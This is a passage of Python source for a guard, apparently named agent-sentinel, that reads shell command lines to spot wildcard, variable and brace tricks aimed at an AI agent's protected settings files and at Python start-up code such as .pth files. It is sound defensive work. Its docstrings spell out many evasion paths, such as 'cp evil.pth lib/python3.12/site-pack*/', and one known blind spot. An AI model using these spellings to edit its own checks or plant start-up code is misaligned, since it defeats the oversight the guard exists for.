    if not own or _ANY_TEXT in tokens or _ANY_NAME in tokens:
        return False  # "*", "$name", text past a bound: the part shows nothing of the name it will have
    if len(own) > _LONGEST_PROTECTED_NAME:
        return False  # more characters of its own than any of these names has
    if tokens[0] == _ANY_GLOB and own[:1] == ["."] and "." not in own[1:] and len(own) == len(tokens) - 1:
        return False  # "*.json", "*.md": a search by extension
    stretches = _ANY_GLOB in tokens  # a "*" stands for any number of characters; every other token for one
    begins = tokens[0] if isinstance(tokens[0], str) else None
    for name in names:
        if begins is not None and name[0] != begins:
            continue
        if not stretches and len(name) != len(tokens):
            continue
        if _could_spell(tokens, name):
            return True
    return False


def _a_protected_name_after(parts: tuple[_Part, ...]) -> tuple[bool, ...]:
    """For each place in a path, whether any part AFTER it could spell one of the names that are
    protected in whatever folder they stand, which is what says whether a part the PowerShell shell
    searches is on the way to one (".../*/settings.json", ".../*/config", ".../*/commands/deploy.md",
    ".../*/settings.jso?"). The answer for a part at `index` is the entry at `index + 1`.

    One backward pass over the path answers it for every part at once. A path may have as many parts
    the shell searches as it has parts, and asking the question again for each of them would cost the
    square of the path's length on a word a command line need only write out.

    A protected folder is normally found INSIDE an ordinary project folder, so judging such a search by
    what stands before it misses the everyday shape of the attack ("repo\\*\\settings.json"), while judging
    it by the name that follows keeps the everyday reads and writes that have the same shape: "app.exe"
    and "latest.log" are protected nowhere, so "build\\*\\app.exe" and "logs\\*\\latest.log" stay ordinary.
    Every part after the search is looked at, not only the next one, because a search that lands in a
    protected folder makes a protected file of everything under it. A name a wildcard may spell counts as
    the spelled-out name does, or one character in the name would be enough to pass ("settings.jso?").

    Where the line is drawn, twice. The names are the entries this module protects and the files it
    protects wherever they stand, NOT every name at all: a search could also land in one of the folders
    whose every entry is protected (".gemini", ".windsurf"), which taken to its end would make
    "Copy-Item notes.md docs\\*\\x.md" a write of an agent's configuration, and with it every write and
    read of that shape in PowerShell. And of those names, the ones that are ordinary words a project
    uses for a folder or a file of its own are left out as well (_ORDINARY_WORDS): "config", "commands"
    and "rules" after a search are "src\\*\\config\\app.ini" and "app\\*\\rules\\main.yml" far more often
    than they are an agent's own folder, and following them refused that everyday work. Both are
    refusals the operator cannot approve under the strict template, on lines that are ordinary work, so
    both stop at their spelled-out name here (".claude\\commands", ".gemini\\x"); a search that begins
    where such a folder of the user's own is found still counts whatever follows it, ordinary word or
    not (_at_the_top).
    """
    after = [False] * (len(parts) + 1)
    for index in reversed(range(len(parts))):
        after[index] = after[index + 1] or _may_spell_a_name(parts[index], _PROTECTED_AFTER_A_SEARCH)
    return tuple(after)


def _at_the_top(parts: tuple[_Part, ...], index: int) -> bool:
    """Whether a path part is still where a protected folder of the user's own is found: nothing before it
    but a root, a drive, "." or "..", a "~", or another part the shell expands.

    A PowerShell wildcard matches a leading ".", so "*\\policy.json", "~\\*\\policy.json" and
    "$env:NAME*\\policy.json" may land in one. Under a folder the line names itself ("build\\*\\app.exe",
    "logs\\*\\latest.log") the search is held inside that folder, and the part stays ordinary unless the
    path spells out a protected name after it (_a_protected_name_after).
    """
    for before, part in enumerate(parts[:index]):
        if not part.text:
            continue  # a leading separator, a UNC path, or the root right after a drive letter
        if not part.plain:
            continue  # a part the shell expands: what it names is not known either
        if part.text in (".", "..") or part.text.startswith("~"):
            continue
        if before == 0 and len(part.text) == 1 and part.text.isalpha() and not parts[1].text:
            continue  # a drive letter: "C:\\*\\policy.json"
        return False
    return True


def _may_be_protected_entry(word: str, shell: str) -> bool:
    """True if the shell may expand a word into an agent's file that the patterns see only spelled out: an
    entry of one of the protected folders (.claude/sett*.json, .git/hoo*/pre-commit, .vscode/*.json) or a
    file protected wherever it stands (CLAUDE.m?, AGENT?.md). A search by extension (*.md) or a bare
    wildcard as the file name does not count.

    After a folder the path names itself, every one of that folder's entries is looked for, searches of
    that shape included (".vscode/*.json"): the folder is spelled out, so what such a search may reach is
    not in doubt. Where no folder is named, only the files protected wherever they stand are looked for,
    and the everyday searches are left out (_may_spell_a_name).
    """
    if not _AN_EXPANSION.search(word):
        return False
    globs = shell != "bash" or not isinstance(word, _Literal)
    parts = _path_parts(word, shell, globs)
    for index, part in enumerate(parts):
        tokens = part.tokens
        if part.plain:
            continue
        own = [token for token in tokens if isinstance(token, str)]
        if len(own) > _LONGEST_PROTECTED_NAME:
            continue  # more characters of its own than any of these names has, so it can spell none of them
        entries = _PROTECTED_ENTRIES.get(parts[index - 1].text.lower(), ()) if index else ()
        if any(_could_spell(tokens, name) for name in entries):
            return True
        if index == len(parts) - 1 and _may_spell_a_name(part, _AGENT_FILE_NAMES):
            return True
    return False


def _could_end(tokens: tuple[Any, ...], ending: str) -> bool:
    """Whether the expansions of a path part could give a name that ENDS with `ending` ("evil.pt?", "*.pth")."""
    left = len(ending)  # characters of the ending still to be spelled, read from its end
    for token in reversed(tokens):
        if not left:
            break
        if token in (_ANY_GLOB, _ANY_TEXT, _ANY_NAME):
            return True  # any text at all: the rest of the ending, and whatever stands before it
        if token != _ANY_ONE and token != ending[left - 1]:
            return False
        left -= 1
    return not left


def _could_be_module(tokens: tuple[Any, ...], module: str) -> bool:
    """Whether the expansions of a path part could give the Python module `module` in any form it is
    imported in: the name itself (a package's folder), or the name and a suffix after a character that
    ends it ("sitecustom?ze", "usercustomiz?.pyc", "agent_sentinel-0.6.?.dist-info"). That is how the
    templates' pattern reads the name, with "\\b" after it, so "sitecustomizer?" is another module.
    """
    reached = {0}  # how much of the name the tokens so far may have spelled, as in _could_spell
    for token in tokens:
        if len(module) in reached and not (isinstance(token, str) and (token.isalnum() or token == "_")):
            return True  # the name is spelled, and what follows it may be a character that ends it
        if token in (_ANY_GLOB, _ANY_TEXT, _ANY_NAME):
            return True  # any text: the rest of the name, and a suffix after it
        if token == _ANY_ONE:
            reached = {at + 1 for at in reached if at < len(module)}
        else:
            reached = {at + 1 for at in reached if at < len(module) and module[at] == token}
        if not reached:
            return False
    return len(module) in reached


def _names_a_plain_folder(part: _Part) -> _Folder | None:
    """The folder with an ordinary name ("site-packages") that a part of a path names, or that the shell
    may expand it to; None for every other part.

    Spelled out, the part is the folder. Through a wildcard or a variable it counts only where the part
    still shows at least half of the name ("site-pack*", "*-packages", "site-p?ckages"), a character a
    "?" stands for counting as shown, since it fixes the length. These names are ordinary words, and
    "rm -rf dist*", "rm s*/model.pth" and "rm -rf build/*" are everyday lines that a looser reading
    would turn into writes to the installation - refusals no operator could approve under the strict
    template. What that leaves unread is written down in SECURITY.md: "lib/python3.12/*/evil.pth".
    """
    tokens = part.tokens
    shown = sum(1 for token in tokens if isinstance(token, str) or token == _ANY_ONE)
    for folder in _PLAIN_FOLDERS:
        if shown * 2 >= len(folder.name) and _could_spell(tokens, folder.name):
            return folder
    return None


def _may_be_an_entry_of(folder: _Folder, part: _Part) -> bool:
    """Whether the part right after a folder with an ordinary name may be one of its protected entries.

    Spelled out, it is what the text pattern says of the path with the folder's own name put in, so that
    a name after "site-pack*" is judged exactly as the same name after "site-packages" is. Through a
    wildcard or a variable, it is any of the folder's modules the part could give, in any form
    (_could_be_module: "agent_sent*", "sitecustom?ze"), the metadata folder of a distribution the
    declaration names, read the same way ("agent_sentinel_mcp-0.7.?.dist-info"), and any name it could
    give that ends as the
    folder's "endings" say ("evil.pt?", "*.pth", "*", "$name"): the folder is named, so what such a
    part may reach there is not in doubt.
    """
    if part.plain:
        return bool(_INSTALLED_CODE.search(f"{folder.name}/{part.text}"))
    return any(_could_be_module(part.tokens, name) for name in (*folder.entries, *folder.metadata)) or any(
        _could_end(part.tokens, ending) for ending in folder.endings)


def _may_reach_installed_code(word: str, shell: str) -> bool:
    """True if the shell may expand a word a command WRITES to into the code agent-sentinel runs from, or
    into what Python runs at every start beside it, where the text pattern sees that only spelled out:
    an entry of "site-packages" that a wildcard or a variable spells (site-packages/agent_sent*/x.py,
    site-packages/evil.pt?, site-packages/$name), the folder's own name spelled that way before such an
    entry (site-pack*/evil.pth), and that name where the path ends there, which is how a file is copied
    INTO the folder (cp evil.pth lib/python3.12/site-pack*/).

    Asked of a write only: the folder is no secret, so reading through such a word is as ordinary as
    reading the spelled-out path. The "." and ".." parts are taken out first, as the system takes them,
    so that a roundabout spelling does not put a part between the folder and its entry.
    """
    if not _AN_EXPANSION.search(word):
        return False
    globs = shell != "bash" or not isinstance(word, _Literal)
    parts: list[_Part] = []
    for part in _path_parts(word, shell, globs):
        if part.text == ".." and parts:
            parts.pop()
        elif part.text not in ("", ".", ".."):
            parts.append(part)
    for index, part in enumerate(parts):
        folder = _names_a_plain_folder(part)
        if folder is None:
            continue
        if index == len(parts) - 1:
            if not part.plain:
                return True  # the path ends at the folder, and the shell expands its name
        elif not (part.plain and parts[index + 1].plain) and _may_be_an_entry_of(folder, parts[index + 1]):
            return True  # (both spelled out is the text pattern's case, which has already answered)
    return False


def installed_code_names(folder_name: str) -> tuple[tuple[str, ...], tuple[str, ...]] | None:
    """For `doctor`, which looks at the real folder: the modules and the endings the declaration protects
    in a folder with an ordinary name ("site-packages"), or None when the name is no such folder's. The
    same declaration the reader's own tests are worked out from, so that doctor keeps no list beside it.
    """
    for folder in _PLAIN_FOLDERS:
        if folder.name == folder_name.lower():
            return folder.entries, folder.endings
    return None


def is_installed_code(folder_name: str, name: str, leave_out: str = "") -> bool:
    """For `doctor`, which lists the real folder: whether an entry of that name directly inside it is one
    the declaration protects there - one of its modules in any form ("sitecustomize.py", "agent_sentinel")
    or a name with one of its endings ("distutils-precedence.pth"). The forms of the module `leave_out`
    do not count (doctor names its own package apart, and its metadata folder is no start-up file)."""
    names = installed_code_names(folder_name)
    if names is None:
        return False
    modules, endings = names
    tokens = tuple(name.lower())
    return name.lower().endswith(endings) or any(
        _could_be_module(tokens, module) for module in modules if module != leave_out)


def _names_installed_code(word: str, shell: str, values: dict[str, list[str]]) -> bool:
    """Whether a word names the installed code as a write to it would: spelled out, in what the same line
    shows its variables to hold, or through a name the shell expands."""
    return any(
        _may_reach_installed_code(candidate, shell)
        or any(_INSTALLED_CODE.search(spelling) for spelling in _spellings(candidate))
        for candidate in _readings(word, shell, values))


def _starts_a_hidden_name(word: str) -> bool:
    """A PowerShell group word that is the start of a hidden protected folder's name: ('.agent-' + 'sentinel')."""
    start = _last_part(word).lower()
    return len(start) >= 3 and start.startswith(".") and any(
        name.startswith(start) and name != start for name in _HIDDEN_FOLDERS)


def _may_name_a_hidden_folder(word: str) -> bool:
    """A word whose last part is a hidden protected folder's name, or the start of one (.agent-s, .cl)."""
    start = _last_part(word).lower()
    return len(start) >= 3 and start.startswith(".") and any(name.startswith(start) for name in _HIDDEN_FOLDERS)


# ---- the text a command line shows for its variables ----------------------------------------

# A variable keeps what the same command line sets it to: "p=~/.agent-s; cp x $p*/policy.json" shows
# where that write lands, while a variable the line never sets shows nothing (the module docstring's
# "Names the shell expands"). These bounds keep the work on one line finite. Each of them fails CLOSED:
# past a bound the name stands for _UNKNOWN, text the reader could not work out, and a path part holding
# one counts as a protected name. A line too large or too tangled to read is asked about, not allowed.
_MAX_VALUES = 64  # names one command line sets, as far as the reader follows them
_MAX_VALUE_CHARS = 128  # of one such text; a longer one is kept as its first _MAX_VALUE_CHARS characters
_MAX_VALUES_PER_NAME = 4  # texts one name may stand for (a line that sets it more than once)
# Rounds of putting those texts into one another, which is how a chain of assignments is followed
# (p=~/.agent-s; q=$p; r=$q ...). One round is not one step: each round puts in what the round before
# worked out, so a chain written in the usual order, with each name set before it is used, is followed
# however long it is, and one written backwards reaches _MAX_SUBSTITUTION_ROUNDS doublings, 15 steps.
_MAX_SUBSTITUTION_ROUNDS = 4
_MAX_RESOLVED = 16  # texts one word is read as, with those values put in
_MAX_RESOLVED_CHARS = 4 * 1024  # of the text put into one of them
_MAX_BRACE_ALTERNATIVES = 16  # of one brace list, put in one at a time (_brace_alternatives)
_MAX_BRACE_READINGS = 64  # readings of one word the brace lists in it add
# Programs that set a variable for the rest of the line: Bash's export and the like, cmd's set.
_VALUE_SETTERS = frozenset({"export", "declare", "typeset", "local", "readonly", "set", "setenv", "env"})
# Those, and sudo, which sets the variables written after it for the program it runs (_git_variable_texts).
_VARIABLE_SETTERS = _VALUE_SETTERS | {"sudo"}
_VARIABLE_NAME = LazyPattern(r"[A-Za-z_]\w*")
_POWERSHELL_VARIABLE = LazyPattern(r"\$\{?(?:env:)?([A-Za-z_][\w:.]*)\}?", re.IGNORECASE)
# The words a shell may write before an assignment, which hide it from a reader that only looks at the
# first word: a brace group or a loop's body ("{ p=x; ...", "do p=x"), the branches of an if, a case's
# "in", and "time", which Bash allows before one. A subshell, "&&", "||", "|" and ";;" end a command of
# their own, so the assignment after them is already the first word there.
_BEFORE_ASSIGNMENT = _KEYWORDS | _HEADERS | {"time", ";;", "elif", "then", "else", "do"}


def _line_values(words: list[str], shell: str, values: dict[str, list[str]]) -> None:
    """Add what this simple command sets its variables to, for the rest of the command line."""
    words = _past_keywords(words, shell)
    if shell == "powershell":
        found = _powershell_assignment(words)
    else:
        assignments = []
        rest = list(words)
        while rest and _ASSIGNMENT.match(rest[0]):
            assignments.append(rest.pop(0))  # p=x of its own, and the prefix form (VAR=value command)
        if rest and _program_name(rest[0]) in _VALUE_SETTERS:
            assignments.extend(word for word in rest[1:] if _ASSIGNMENT.match(word))
        # The text keeps the word's type: a _Literal says every wildcard and brace in it was quoted,
        # which is what tells _cut_shows_nothing whether a brace list in the text is one at all.
        found = [(word.partition("=")[0].rstrip("+").partition("[")[0],
                  type(word)(word.partition("=")[2])) for word in assignments]
    for name, value in found:
        _remember_value(values, name, value, shell)


def _past_keywords(words: list[str], shell: str) -> list[str]:
    """The words from the first one that may be an assignment, with the keywords before it dropped.

    A shell keyword in front of an assignment must not hide it: "{ p=~/.agent-s; cp x $p*/policy.json; }",
    "if true; then p=...", "while :; do p=...", "for f in x; do p=..." all set p for the rest of the line.
    A name after "function" or "coproc" is dropped with the keyword, as _strip_keywords drops it.
    """
    rest = list(words)
    while rest and rest[0] in _BEFORE_ASSIGNMENT:
        keyword = rest.pop(0)
        if keyword == "function" and rest:
            rest.pop(0)  # the function's name
        elif keyword == "coproc" and len(rest) > 1 and rest[1] in _COMPOUND_STARTS:
            rest.pop(0)  # the coprocess's name
        if shell == "powershell" and rest and rest[0] == _GROUP:
            rest.pop(0)  # the condition of if ( ... ) or while ( ... ), read as commands of its own
    return rest


def _powershell_assignment(words: list[str]) -> list[tuple[str, str]]:
    """The name and text of "$p = 'x'", "$p= 'x'", "$p='x'" and their $env:NAME and ${p} forms."""
    if not words:
        return []
    if len(words) >= 3 and _POWERSHELL_VARIABLE.fullmatch(words[0]) and words[1] == "=":
        return [(_POWERSHELL_VARIABLE.fullmatch(words[0]).group(1), words[2])]
    found = re.fullmatch(r"(\$\{?(?:env:)?[A-Za-z_][\w:.]*\}?)=(.*)", words[0], re.DOTALL | re.IGNORECASE)
    if found is None:
        return []
    name = _POWERSHELL_VARIABLE.fullmatch(found.group(1)).group(1)
    return [(name, found.group(2) or (words[1] if len(words) > 1 else ""))]


def _remember_value(values: dict[str, list[str]], name: str, value: str, shell: str) -> None:
    """Keep a text a name may stand for, under the name as written and lowercased (cmd and PowerShell
    do not mind the case).

    A text too long to keep whole is kept as its first _MAX_VALUE_CHARS characters where the reader can
    see that the cut takes nothing away from it (_cut_shows_nothing): a path part is spelled from its
    start, so the start of the text is what says where a word using the name lands, and a name that
    stands for 300 characters of a commit message is not a name that may stand for a protected folder.

    A text the reader cannot keep even as a prefix - one whose cut could hide a protected name, one more
    than _MAX_VALUES_PER_NAME for this name, or a name past _MAX_VALUES - makes the name stand for
    _UNKNOWN instead: the line sets it, so a word using it is read as one whose landing place the reader
    could not work out. The name is kept either way, so that only the names the line really sets are
    read that way.
    """
    if not name or not value:
        return
    if len(value) > _MAX_VALUE_CHARS:
        value = value[:_MAX_VALUE_CHARS] if _cut_shows_nothing(value, shell) else _UNKNOWN
    # The bound is on the NAMES one line sets. Each is kept under two keys where its case differs, so
    # counting keys would halve it for the upper-case names people give environment variables.
    names = {key.lower() for key in values}
    past_the_names = name.lower() not in names and len(names) >= _MAX_VALUES
    for key in dict.fromkeys((name, name.lower())):
        kept = values.get(key)
        if kept is None:
            kept = values[key] = []
        if kept[:1] == [_UNKNOWN]:
            continue
        if value == _UNKNOWN or len(kept) >= _MAX_VALUES_PER_NAME or past_the_names:
            kept.clear()
            kept.append(_UNKNOWN)
        elif value not in kept:
            kept.append(value)


def _cut_shows_nothing(value: str, shell: str) -> bool:
    """Whether the characters dropped from a text longer than _MAX_VALUE_CHARS can hold nothing the
    reader looks for, so that the prefix it keeps says as much about where a word using the name lands
    as the whole text would.

    The prefix is read exactly as the whole text would be, up to the part the cut falls in: a path part
    is spelled from its start, so every part before that one is kept whole. What is left to look at is
    that part and the text after it, from the last separator the prefix holds. The cut hides nothing
    there when no part of it is a protected name, it does not end in a separator (which would leave the
    word's own text after the name to begin a part of its own), and its last part - which runs into that
    text - could not spell the START of a protected name ("...nel/.agent-s", with "*/policy.json"
    written after the name; "...work/clau[d]", with "e.md" written after it).

    Whether something there is an expansion is asked of the reader itself, part by part, and not of the
    characters an expansion is written with. A text that may turn into any text at all - a wildcard, a
    variable, a command's output - could hold a separator and a name after it, so the cut is given up
    on. One that may turn into any ONE character cannot: it neither lengthens the part nor splits it,
    and the test on the start of a name is asked of what the part may spell rather than of its
    characters, so it holds for such a part as it does for plain text. A "%" or a "!" that stands on
    its own is an expansion in neither shell, and a brace list in a QUOTED assignment is not one either,
    since Bash expands braces before it expands a name. An unquoted brace list is: Bash expands it where
    the assignment is written, and the first word it gives is still the assignment, so what the name is
    set to is not shown ("p=yyy.../{.agent-sen,x}tinel" sets p to the protected path). So an everyday
    long commit message holding a percentage, a "[BREAKING]" tag or a "#42 !" is no longer thrown away,
    and nor is a quoted "{a,b}".
    """
    separators = _PATH_SEPARATORS + "," if shell == "powershell" else _PATH_SEPARATORS
    start = max(value.rfind(separator, 0, _MAX_VALUE_CHARS) for separator in separators) + 1
    rest = value[start:]
    if _SECRET_WORD.search(rest) or _PROTECTED_TARGET.search(rest):
        return False
    braces = not isinstance(value, _Literal)
    parts = _path_parts(rest, shell, True, braces=braces)
    if not parts[-1].text:
        return False
    if any(token in (_ANY_GLOB, _ANY_TEXT, _ANY_NAME) for part in parts for token in part.tokens):
        return False
    if any(_may_spell_a_name(part, _NAMES_A_CUT_MAY_HIDE) for part in parts[:-1]):
        return False
    # The folders with an ordinary name are told only together with the entry that follows them, so a cut
    # that falls right inside one ("...lib/site-packages/<cut>") drops exactly what would have said so.
    kept = _path_parts(value[:start], shell, True, braces=braces)
    if len(kept) > 1 and _names_a_plain_folder(kept[-2]) is not None:
        return False
    return not (_may_start_a_protected_name(parts[-1]) or _may_start_a_plain_folder(parts[-1]))


def _may_start_a_protected_name(part: _Part) -> bool:
    """Whether a part of a path could spell the start of one of the protected names, the whole of one
    included: the word's own text goes on after the part, so a part that spells ".agent-s" or "clau[d]"
    is a part a protected name may be completed in.

    Every token here stands for exactly one character, because the caller has already given up on a
    part that may become any text at all. So the part can only spell the first len(tokens) characters
    of a name, and only of a name that begins as it does, which makes this a walk over the names and
    little more - it is asked of every long text a command line sets a name to.
    """
    tokens = part.tokens
    if any(token in (_ANY_GLOB, _ANY_TEXT, _ANY_NAME) for token in tokens):
        return True  # text that may be anything may be the start of anything
    begins = tokens[0] if tokens and isinstance(tokens[0], str) else None
    for name in _EVERY_PROTECTED_NAME:
        if begins is not None and name[0] != begins:
            continue
        if len(name) >= len(tokens) and _could_spell(tokens, name[:len(tokens)]):
            return True
    return False


def _may_start_a_plain_folder(part: _Part) -> bool:
    """Whether a part of a path could spell the start of a folder with an ordinary name, the whole of it
    included, and shows at least half of that name: "site-pack", with "ages/evil.pth" written after it.

    The same half as _names_a_plain_folder asks of a part with a wildcard in it, for the same reason. The
    start of such a name is an ordinary word of its own ("dist", "site"), and a long path that ends in
    one is everyday work - an agent's own scratch folder is often longer than the reader keeps whole -
    so a shorter start than that is read as the plain text it is, and SECURITY.md says so.
    """
    tokens = part.tokens
    return any(len(folder.name) >= len(tokens) and len(tokens) * 2 >= len(folder.name)
               and _could_spell(tokens, folder.name[:len(tokens)]) for folder in _PLAIN_FOLDERS)


def _capped(texts: list[str], bound: int) -> list[str]:
    """`texts`, with _UNKNOWN in place of the ones past `bound`: what the reader had to drop it could
    not read, and a word read with it counts as naming a protected file."""
    return texts if len(texts) <= bound else [*texts[:bound - 1], _UNKNOWN]


def _follow_chains(values: dict[str, list[str]], shell: str) -> None:
    """Put what the line shows for one name into the texts of the others, so that a chain of assignments
    is followed: "p=~/.agent-s; q=$p; cp x $q*/policy.json" shows where that write lands as plainly as the
    one-step form does.

    Each round puts in what the round before worked out, _MAX_SUBSTITUTION_ROUNDS rounds of it, and the
    rounds stop as soon as one changes nothing. A name whose text STILL names another name the line sets
    when the rounds run out - a chain longer than they reach - stands for _UNKNOWN, so a chain the reader
    cannot follow to its end fails closed. That a name's text changed in the last round says nothing
    about that: by then it may be worked out in full, and a chain the reader did follow must not be
    thrown away, which would turn the bound into a refusal of the everyday lines it also reads.

    A name in its own text is left as written: "PATH=$HOME/bin:$PATH" says what the name held before
    this line, which is no more shown here than what any variable the line does not set holds.

    A RING of names ("a=$b; b=$c; c=$a") is one case or the other depending on where the rounds leave
    it, and it is the ordinary one that is usual. Where the rounds come round the ring, every name in it
    ends up in its own text, which is the case just above: the name says only what it held before the
    line, and a word using it is ordinary. Where the rounds stop part way round, the name still names
    another name the line sets and stands for _UNKNOWN, which fails closed. Which of the two happens
    turns on how the ring's length meets the way a round works - each round puts in what the round
    before worked out, and does so name by name, so a name later in the line gains from the names before
    it in the same round - and so the edge is NOT monotone in the ring's size: rings of up to ten names
    come round and are ordinary, a ring of eleven does not and fails closed, and a ring of sixteen comes
    round and is ordinary again. Either way the ring shows nowhere for a write to land, so neither
    answer lets a write through.
    """
    for _ in range(_MAX_SUBSTITUTION_ROUNDS):
        if not _one_round(values, shell):
            break
    for key in _still_naming_a_name(values, shell):
        values[key] = [_UNKNOWN]


def _one_round(values: dict[str, list[str]], shell: str) -> bool:
    """One round of putting the texts the line shows for its names into one another; True if any changed."""
    changed = False
    for key, texts in list(values.items()):
        itself = {name: values.pop(name) for name in dict.fromkeys((key, key.lower())) if name in values}
        found: list[str] = []
        put_in = False
        for text in texts:
            more = _resolved(text, shell, values)
            found.extend(more[1:] if len(more) > 1 else more)
            put_in = put_in or len(more) > 1
        values.update(itself)
        if put_in:
            values[key] = _capped(list(dict.fromkeys(found)), _MAX_VALUES_PER_NAME)
            changed = True
    return changed


def _still_naming_a_name(values: dict[str, list[str]], shell: str) -> list[str]:
    """The names whose texts another round would still change: the ones left standing for another name's
    text when the rounds ran out. A name in its own text does not count (see _follow_chains)."""
    found: list[str] = []
    for key, texts in list(values.items()):
        itself = {name: values.pop(name) for name in dict.fromkeys((key, key.lower())) if name in values}
        if any(len(_resolved(text, shell, values)) > 1 for text in texts):
            found.append(key)
        values.update(itself)
    return found


def _shown_for(word: str, start: int, end: int, shell: str, values: dict[str, list[str]]) -> list[str]:
    """What the command line shows the expansion word[start:end] may stand for: the texts the line sets
    its name to, and the text written inside a ${ } (${p:-.agent-s}, ${p/x/.agent-s})."""
    piece = word[start:end]
    if piece in (_SUBST, _GROUP):
        return values.get(piece, [])
    braced = piece.startswith("${") and piece.endswith("}")
    if braced:
        inner = piece[2:-1].lstrip("!#")  # ${!p} and ${#p} name p too
    elif piece.startswith("$"):
        inner = piece[1:]
    elif len(piece) > 2 and piece[0] in "%!" and piece[-1] == piece[0]:
        inner = piece[1:-1]
    else:
        return []
    if shell == "powershell" and inner.lower().startswith("env:"):
        inner = inner[4:]
    name = _VARIABLE_NAME.match(inner)
    found = list(values.get(name.group()) or values.get(name.group().lower()) or []) if name else []
    # A name the line sets to a command's output (p=$(echo ~/.agent-s)) keeps what that command shows.
    found = [text for value in found for text in (values.get(value, ()) if value in (_SUBST, _GROUP) else (value,))]
    written = _written_inside(inner[name.end():]) if braced and name else ""
    if written:
        found.append(written)  # ${p:-.agent-s}: the text the line writes inside the expansion itself
    return _capped(found, _MAX_VALUES_PER_NAME)


# What the operators written after a name inside a "${ }" do with the text after them. Only these write a
# text the expansion may really give: a default or an alternative (${p:-d}, ${p=d}, ${p:+d}), and the
# replacement of a substitution (${p/a/b}). The others write something that can never appear in what the
# expansion gives - a pattern that is REMOVED (${p#x}, ${p%%x}), an index (${p:1:2}), an error message
# (${p:?msg}), a case change (${p^^}) or a transformation (${p@Q}) - and reading one as a text the name may
# stand for turns the commonest expansion in shell scripting into a protected name ("base=${file%.*}").
_DEFAULT_OPERATORS = (":-", ":=", ":+", "-", "=", "+")


def _written_inside(rest: str) -> str:
    """The text written after a name inside a "${ }" that the expansion may really give, "" for none."""
    for operator in _DEFAULT_OPERATORS:
        if rest.startswith(operator):
            return rest[len(operator):]
    if rest.startswith("/"):
        # ${p/a/b}, ${p//a/b}, ${p/#a/b}, ${p/%a/b}: "b" is put in place of the pattern, so it appears.
        put = rest.lstrip("/").lstrip("#%")
        return put.partition("/")[2] if "/" in put else ""
    return ""


def _substitution_values(commands: list[_Command], values: dict[str, list[str]]) -> None:
    """What a $( ), a backtick or a PowerShell group may give, as far as the line shows it: the words
    written inside one that name a hidden protected folder or start its name. "cp x $(echo
    ~/.agent-s)*/policy.json" spells that start in the command it runs, where the reader can see it."""
    for command in commands:
        for word in (command.written, *command.words):
            if _may_name_a_hidden_folder(word):
                _remember_value(values, _SUBST, word, command.shell)
                _remember_value(values, _GROUP, word, command.shell)


def _resolved(word: str, shell: str, values: dict[str, list[str]]) -> tuple[str, ...]:
    """The word as written, and what it reads as with the text the same command line shows put in.

    The work is linear in the word: a run of characters that stand for themselves is taken whole, a name
    the line gives one text is put in place, and a name it gives several makes the readings branch. Past
    _MAX_RESOLVED readings, or _MAX_RESOLVED_CHARS of text put in, the rest of the word is read as
    _UNKNOWN, so a word with more readings than the reader keeps counts as naming a protected file
    instead of being read as though the line had never set those names.
    """
    if not _AN_EXPANSION.search(word) or (not values and "${" not in word):
        return (word,)
    texts: list[list[str]] = [[]]
    put_in = 0  # characters of text put in, against _MAX_RESOLVED_CHARS
    changed = False
    i, plain, n = 0, 0, len(word)
    while i < n:
        end = _expansion_end(word, i, shell, True)
        if end == i:
            i += 1
            continue
        shown = _shown_for(word, i, end, shell, values)
        if not shown:
            i = end  # a name the line does not set: the expansion stays as written
            continue
        if put_in + _MAX_VALUE_CHARS > _MAX_RESOLVED_CHARS or len(texts) * len(shown) > _MAX_RESOLVED:
            shown = [_UNKNOWN]  # more than the reader keeps: it could not work this word out
        for text in texts:
            text.append(word[plain:i])  # the run of characters since the last text put in
        if len(shown) == 1:
            for text in texts:
                text.append(shown[0])
        else:
            texts = [[*text, value] for text in texts for value in shown]
        put_in += max(len(value) for value in shown)
        changed = True
        i = plain = end
    if not changed:
        return (word,)
    for text in texts:
        text.append(word[plain:])
    return (word, *dict.fromkeys(type(word)(found) for text in texts if (found := "".join(text)) != word))


def _readings(word: str, shell: str, values: dict[str, list[str]]) -> tuple[str, ...]:
    """Every reading of a word the name tests are asked of: what _resolved makes of it, and each of
    those with one alternative of one of its Bash brace lists put in.

    A brace list that holds a WHOLE protected name ("{.claude,x}/settings.json", "cat {x,.aws}/y")
    spells none of that name outside the braces, so neither the path read part by part (_may_be_hidden,
    where the list is text that may become anything) nor the text patterns (which see "{.claude," and
    ".claude}") find it. Putting each alternative in and asking the same questions of the result does.
    """
    readings = _resolved(word, shell, values)
    if shell != "bash" or "{" not in word:
        return readings
    found = list(readings)
    for reading in readings:
        found.extend(_brace_alternatives(reading))
        if len(found) > _MAX_BRACE_READINGS:
            return readings  # more than the reader puts in: the lists are read as before (see below)
    return tuple(dict.fromkeys(found))


def _brace_alternatives(word: str) -> list[str]:
    """The word with each alternative of each of its Bash brace lists put in, one list at a time.

    One list at a time, and not every combination of them, so that the work is the word's length times
    the alternatives in it rather than their product: a name inside one list is what this is for.
    A quoted list is no list (_Literal), and "{a..z}" is left as written, since what it stands for is
    not spelled in it.

    This bound does NOT fail closed, deliberately, and it is the only one in the module that does not.
    What it adds are readings that can only find a name the reader would otherwise miss, so giving up on
    a word with many lists in it would turn an everyday "cp {a,b,c}/{d,e,f}/x out/" into a refusal the
    operator cannot approve, to no one's gain. A list the reader does not put in is read as the text it
    may become, part by part, exactly as every list was read before.
    """
    if isinstance(word, _Literal):
        return []
    found: list[str] = []
    i, n = 0, len(word)
    while i < n and len(found) <= _MAX_BRACE_READINGS:
        if word[i] != "{":
            i += 1
            continue
        end = _expansion_end(word, i, "bash", True)
        inner = word[i + 1:end - 1]
        if end <= i or word[end - 1:end] != "}" or "," not in inner:
            i += 1
            continue  # not a list the reader reads: a lone "{", a "{a..z}", or one past _MAX_EXPANSION_CHARS
        found.extend(word[:i] + alternative + word[end:]
                     for alternative in inner.split(",")[:_MAX_BRACE_ALTERNATIVES])
        i = end
    return found


def _past_a_bound(word: str, shell: str) -> bool:
    """Whether a word counts only because the reader had to give up on part of it rather than because
    of anything the word shows.

    Each of the reader's bounds leaves the same mark: a part that may be any text at all. Five of them
    are reached while working out what the line sets a name to, and leave _UNKNOWN in the word's text;
    the other two are reached on the word itself - a path of more than _MAX_PATH_PARTS parts, and an
    expansion of more than _MAX_EXPANSION_CHARS characters - and leave no such text behind. All seven
    are the same thing to tell the operator, so all seven are looked for here.
    """
    globs = shell != "bash" or not isinstance(word, _Literal)
    return any(_ANY_NAME in part.tokens for part in _path_parts(word, shell, globs))


def _expanded_word(command: _Command, values: dict[str, list[str]]) -> tuple[str, bool] | None:
    """A word of the command that the shell may expand to a protected name, if any (as it is read), and
